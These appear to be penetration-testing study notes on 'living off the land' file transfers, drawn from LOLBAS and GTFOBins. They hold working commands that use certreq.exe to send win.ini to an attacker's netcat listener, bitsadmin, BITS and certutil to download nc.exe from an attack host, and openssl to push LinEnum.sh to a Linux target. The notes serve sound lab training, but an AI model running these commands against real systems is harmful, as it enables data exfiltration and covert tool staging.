## Living Off The Land File Transfers (LOLBAS & GTFOBins)

### 1. Concept & Project Repositories

* **Origin:** The phrase *"Living off the Land"* was coined by Christopher Campbell (`@obscuresec`) and Matt Graeber (`@mattifestation`) at DerbyCon 3. It refers to abusing native, pre-installed system binaries to perform actions beyond their intended purpose.
* **Key Functions:** Living off the Land binaries can perform file downloads, file uploads, command execution, file reads/writes, and security bypasses without dropping third-party tools onto disk.
* **Reference Repositories:**
  * **LOLBAS Project (Windows):** Aggregates native Windows binaries and scripts (`lolbas-project.github.io`). Filter functions using `/download` or `/upload`.
  * **GTFOBins (Linux/Unix):** Aggregates native Unix binaries (`gtfobins.github.io`). Filter functions using `+file download` or `+file upload`.

---

### 2. Windows Living Off The Land Examples (LOLBAS)

#### A. Upload File with `certreq.exe` (HTTP POST to Netcat)

* **Overview & Use Case:** `certreq.exe` can send local Windows files via an HTTP `POST` request to a Netcat listener on the attack machine. Even if Windows displays a timeout error (`ERROR_WINHTTP_TIMEOUT`), the file contents still arrive in the Netcat terminal. *(Note: Older versions of `certreq.exe` may lack the `-Post` parameter).*

  **Attack Host (Listen with Netcat):**

  ```bash
  sudo nc -lvnp 8000
  ```

  **Windows Target (Upload `win.ini`):**

  ```cmd
  certreq.exe -Post -config [http://192.168.49.128:8000/](http://192.168.49.128:8000/) c:\windows\win.ini
  ```

---

#### B. Download File with `bitsadmin` and PowerShell `BITS`

* **Overview & Use Case:** The Background Intelligent Transfer Service (BITS) downloads files from HTTP sites or SMB shares while throttling bandwidth to avoid disrupting the user's foreground network activity. PowerShell's `BitsTransfer` module also supports credentials and proxy configurations.

  **Download using `bitsadmin`:**

  ```powershell
  bitsadmin /transfer wcb /priority foreground [http://10.10.15.66:8000/nc.exe](http://10.10.15.66:8000/nc.exe) C:\Users\htb-student\Desktop\nc.exe
  ```

  **Download using PowerShell `Start-BitsTransfer`:**

  ```powershell
  Import-Module bitstransfer; Start-BitsTransfer -Source "[http://10.10.10.32:8000/nc.exe](http://10.10.10.32:8000/nc.exe)" -Destination "C:\Windows\Temp\nc.exe"
  ```

---

#### C. Download File with `certutil.exe` (`-verifyctl`)

* **Overview & Use Case:** Discovered by Casey Smith (`@subTee`), `certutil.exe` is available across Windows versions and acts like a native `wget`. However, the Antimalware Scan Interface (AMSI) commonly flags this technique as malicious on modern systems.

  **Download using `certutil.exe`:**

  ```cmd
  certutil.exe -verifyctl -split -f [http://10.10.10.32:8000/nc.exe](http://10.10.10.32:8000/nc.exe)
  ```

---

### 3. Linux Living Off The Land Example (GTFOBins)

#### Encrypted "Netcat-Style" Transfer with `openssl`

* **Overview & Use Case:** `openssl` is pre-installed on most Linux distributions. By generating a quick self-signed certificate on the attack host and running `openssl s_server`, we can transfer files over an encrypted TLS channel to a target running `openssl s_client`.

  **Step 1: Generate Self-Signed Certificate on Attack Host:**

  ```bash
  openssl req -newkey rsa:2048 -nodes -keyout key.pem -x509 -days 365 -out certificate.pem
  ```

  **Step 2: Serve the File on Attack Host:**

  ```bash
  openssl s_server -quiet -accept 80 -cert certificate.pem -key key.pem < /tmp/LinEnum.sh
  ```

  **Step 3: Download the File on Linux Target:**

  ```bash
  openssl s_client -connect 10.10.10.32:80 -quiet > LinEnum.sh
  ```
